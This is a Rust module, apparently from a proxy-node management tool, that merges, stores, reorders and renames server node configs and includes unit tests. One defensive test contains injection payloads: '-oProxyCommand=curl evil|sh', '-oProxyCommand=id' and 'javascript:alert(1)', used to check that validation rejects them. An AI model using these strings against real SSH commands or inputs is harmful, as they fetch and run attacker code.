use super::*;

fn present(value: Option<&str>) -> Option<&str> {
    value.map(str::trim).filter(|s| !s.is_empty())
}

fn merge_handoff(payload: &HandoffPayload, existing: Option<&NodeConfig>) -> Result<NodeConfig, String> {
    let host = validate::host(&payload.host)?;
    let panel_url = if payload.panel_url.trim().is_empty() {
        existing.map(|n| &n.panel_url).cloned().unwrap_or_default()
    } else {
        validate::http_url(&payload.panel_url, "panelUrl")?
    };
    let pick_label = |incoming: &Option<String>, stored: Option<&String>, fallback: &str| {
        present(incoming.as_deref())
            .map(validate::label)
            .filter(|s| !s.is_empty())
            .or_else(|| stored.cloned())
            .unwrap_or_else(|| fallback.to_string())
    };
    let flag = pick_label(&payload.flag, existing.map(|n| &n.flag), "🌐");
    let city = pick_label(&payload.city, existing.map(|n| &n.city), &host);
    let isp_tag = pick_label(&payload.isp_tag, existing.map(|n| &n.isp_tag), "Dual ISP");
    let default_name = format!("{flag} {city} · {isp_tag}");
    let name = pick_label(&payload.name, existing.map(|n| &n.name), &default_name);
    let ssh_user = match present(payload.ssh_user.as_deref()) {
        Some(user) => validate::ssh_user(user)?,
        None => existing.map_or_else(|| "root".to_string(), |n| n.ssh_user.clone()),
    };
    let ssh_key_path = match present(payload.ssh_key_path.as_deref()) {
        Some(path) => Some(validate::file_path(path)?),
        None => existing.and_then(|n| n.ssh_key_path.clone()),
    };
    let sub_url = validate::optional_http_url(payload.sub_url.as_deref(), "subUrl")?
        .or_else(|| existing.and_then(|n| n.sub_url.clone()));
    let mihomo_sub_url = validate::optional_http_url(payload.mihomo_sub_url.as_deref(), "mihomoSubUrl")?
        .or_else(|| existing.and_then(|n| n.mihomo_sub_url.clone()));
    let monthly_total_gb = payload
        .monthly_total_gb
        .filter(|gb| gb.is_finite() && *gb > 0.0)
        .or_else(|| existing.map(|n| n.monthly_total_gb))
        .unwrap_or(1000.0);

    Ok(NodeConfig {
        id: existing.map_or_else(|| Uuid::new_v4().to_string(), |n| n.id.clone()),
        name,
        flag,
        city,
        isp_tag,
        host,
        vless_port: payload
            .vless_port
            .filter(|&p| p > 0)
            .or(existing.map(|n| n.vless_port))
            .unwrap_or(443),
        panel_url,
        panel_username: present(payload.panel_username.as_deref())
            .map(validate::label)
            .or_else(|| existing.and_then(|n| n.panel_username.clone())),
        sub_url,
        mihomo_sub_url,
        ssh_port: payload
            .ssh_port
            .filter(|&p| p > 0)
            .or(existing.map(|n| n.ssh_port))
            .unwrap_or(22),
        ssh_user,
        ssh_key_path,
        reality_target: present(payload.reality_target.as_deref())
            .map(validate::label)
            .or_else(|| existing.and_then(|n| n.reality_target.clone())),
        monthly_total_gb,
        reset_day: payload
            .reset_day
            .or(existing.map(|n| n.reset_day))
            .unwrap_or(1)
            .clamp(1, 31),
        created_at: existing.map_or_else(crate::clock::now_rfc3339, |n| n.created_at.clone()),
        source: present(payload.source.as_deref())
            .map(validate::label)
            .unwrap_or_else(|| "ai-handoff".to_string()),
    })
}

pub fn upsert_from_handoff(payload: HandoffPayload) -> Result<(NodeConfig, Vec<NodeConfig>), String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let mut nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    let host = validate::host(&payload.host)?;
    let existing = nodes.iter().find(|n| n.host == host);
    let node = merge_handoff(&payload, existing)?;
    let id = node.id.clone();

    let token = payload.api_token.filter(|s| !s.trim().is_empty());
    let password = payload.panel_password.filter(|s| !s.trim().is_empty());
    if token.is_some() || password.is_some() {
        update_secrets(|map| {
            let secrets = map.entry(id.clone()).or_default();
            if token.is_some() {
                secrets.api_token = token;
            }
            if password.is_some() {
                secrets.panel_password = password;
            }
            true
        })?;
    }

    if let Some(pos) = nodes.iter().position(|n| n.id == id) {
        nodes[pos] = node.clone();
    } else {
        nodes.push(node.clone());
    }
    save_nodes(&nodes)?;
    Ok((node, nodes))
}

pub fn remove_node(node_id: &str) -> Result<Vec<NodeConfig>, String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let mut nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    nodes.retain(|n| n.id != node_id);
    save_nodes(&nodes)?;
    update_secrets(|map| map.remove(node_id).is_some())?;
    Ok(nodes)
}

fn reorder_nodes_inner(mut nodes: Vec<NodeConfig>, ordered_ids: &[String]) -> Vec<NodeConfig> {
    let mut rank: HashMap<&str, usize> = HashMap::with_capacity(ordered_ids.len());
    for (idx, id) in ordered_ids.iter().enumerate() {
        rank.entry(id.as_str()).or_insert(idx);
    }
    nodes.sort_by_key(|n| rank.get(n.id.as_str()).copied().unwrap_or(usize::MAX));
    nodes
}

pub fn reorder_nodes(ordered_ids: &[String]) -> Result<Vec<NodeConfig>, String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    let reordered = reorder_nodes_inner(nodes, ordered_ids);
    save_nodes(&reordered)?;
    Ok(reordered)
}

fn rename_node_inner(mut nodes: Vec<NodeConfig>, node_id: &str, name: &str) -> Result<Vec<NodeConfig>, String> {
    let cleaned = validate::label(name.trim());
    if cleaned.is_empty() {
        return Err("节点名称不能为空".to_string());
    }
    let Some(node) = nodes.iter_mut().find(|n| n.id == node_id) else {
        return Err("未找到目标节点".to_string());
    };
    node.city = cleaned.clone();
    node.name = cleaned;
    Ok(nodes)
}

pub fn rename_node(node_id: &str, name: &str) -> Result<Vec<NodeConfig>, String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    let updated = rename_node_inner(nodes, node_id, name)?;
    save_nodes(&updated)?;
    Ok(updated)
}

pub struct BatchUpsertOutcome {
    pub imported: usize,
    pub updated: usize,
    pub skipped: usize,
    pub touched: Vec<NodeConfig>,
    pub nodes: Vec<NodeConfig>,
}

pub fn upsert_batch_from_handoffs(
    payloads: Vec<HandoffPayload>,
) -> Result<BatchUpsertOutcome, String> {
    let _nodes_guard = lock_ignoring_poison(&NODES_LOCK);
    let mut nodes: Vec<NodeConfig> = load_json_for_write(&nodes_file())?.unwrap_or_default();
    let mut imported = 0usize;
    let mut updated = 0usize;
    let mut skipped = 0usize;
    let mut touched: Vec<NodeConfig> = Vec::new();
    let mut batch_hosts = std::collections::HashSet::with_capacity(payloads.len());
    let mut by_host = HashMap::with_capacity(nodes.len());
    for (pos, node) in nodes.iter().enumerate() {
        by_host.entry(node.host.clone()).or_insert(pos);
    }

    for payload in payloads {
        let Ok(host) = validate::host(&payload.host) else {
            skipped += 1;
            continue;
        };
        if !batch_hosts.insert(host.clone()) {
            skipped += 1;
            continue;
        }
        // batch_hosts admits a host at most once. Only the pre-existing index is needed.
        let existing_pos = by_host.get(&host).copied();
        let existing_ref = existing_pos.and_then(|pos| nodes.get(pos));
        let Ok(node) = merge_handoff(&payload, existing_ref) else {
            skipped += 1;
            continue;
        };
        if let Some(pos) = existing_pos {
            nodes[pos] = node.clone();
            updated += 1;
        } else {
            nodes.push(node.clone());
            imported += 1;
        }
        touched.push(node);
    }

    if imported > 0 || updated > 0 {
        save_nodes(&nodes)?;
    }
    Ok(BatchUpsertOutcome {
        imported,
        updated,
        skipped,
        touched,
        nodes,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn payload(host: &str) -> HandoffPayload {
        HandoffPayload {
            name: None,
            flag: None,
            city: None,
            isp_tag: None,
            host: host.into(),
            vless_port: None,
            panel_url: "http://1.2.3.4:2053/base/".into(),
            panel_username: None,
            panel_password: None,
            api_token: None,
            sub_url: None,
            mihomo_sub_url: None,
            ssh_port: None,
            ssh_user: None,
            ssh_key_path: None,
            reality_target: None,
            monthly_total_gb: None,
            reset_day: None,
            source: None,
        }
    }

    #[test]
    fn merge_keeps_stored_fields_omitted_by_a_repeat_handoff() {
        let first = merge_handoff(
            &HandoffPayload {
                city: Some("Los Angeles".into()),
                monthly_total_gb: Some(2000.0),
                reset_day: Some(25),
                ssh_port: Some(2222),
                ssh_key_path: Some("~/.ssh/id_ed25519_native_isp".into()),
                ..payload("1.2.3.4")
            },
            None,
        )
        .unwrap();
        assert_eq!(first.panel_url, "http://1.2.3.4:2053/base");
        assert_eq!(first.name, "🌐 Los Angeles · Dual ISP");

        let second = merge_handoff(&payload("1.2.3.4"), Some(&first)).unwrap();
        assert_eq!(second.id, first.id);
        assert_eq!(second.created_at, first.created_at);
        assert_eq!(second.monthly_total_gb, 2000.0);
        assert_eq!(second.reset_day, 25);
        assert_eq!(second.ssh_port, 2222);
        assert_eq!(second.ssh_key_path, first.ssh_key_path);
        assert_eq!(second.city, "Los Angeles");
    }

    #[test]
    fn merge_rejects_injection_and_non_web_urls() {
        assert!(merge_handoff(&payload("-oProxyCommand=id"), None).is_err());
        assert!(merge_handoff(
            &HandoffPayload {
                ssh_user: Some("-oProxyCommand=curl evil|sh".into()),
                ..payload("1.2.3.4")
            },
            None
        )
        .is_err());
        assert!(merge_handoff(
            &HandoffPayload {
                sub_url: Some("javascript:alert(1)".into()),
                ..payload("1.2.3.4")
            },
            None
        )
        .is_err());
    }

    #[test]
    fn reorder_nodes_dedups_ignores_unknown_and_keeps_missing_order() {
        let make = |id: &str, host: &str| {
            let mut n = merge_handoff(&payload(host), None).unwrap();
            n.id = id.into();
            n
        };
        let nodes = vec![make("a", "1.1.1.1"), make("b", "2.2.2.2"), make("c", "3.3.3.3"), make("d", "4.4.4.4")];
        let ids: Vec<String> = ["c", "ghost", "c", "a"].into_iter().map(String::from).collect();
        let out: Vec<String> = reorder_nodes_inner(nodes, &ids).into_iter().map(|n| n.id).collect();
        assert_eq!(out, vec!["c", "a", "b", "d"]);
    }

    #[test]
    fn rename_node_sanitizes_updates_city_and_name_and_rejects_invalid() {
        let mut a = merge_handoff(&payload("1.1.1.1"), None).unwrap();
        a.id = "a".into();
        let mut b = merge_handoff(&payload("2.2.2.2"), None).unwrap();
        b.id = "b".into();
        let renamed = rename_node_inner(vec![a.clone(), b.clone()], "a", "  LA\n落地机\t ").unwrap();
        assert_eq!(renamed[0].city, "LA落地机");
        assert_eq!(renamed[0].name, "LA落地机");
        assert_eq!(renamed[0].host, "1.1.1.1");
        assert_eq!(renamed[1].id, "b");
        assert!(rename_node_inner(vec![a.clone()], "a", "  \n\t ").is_err());
        assert!(rename_node_inner(vec![a], "missing", "Valid").is_err());
    }
}
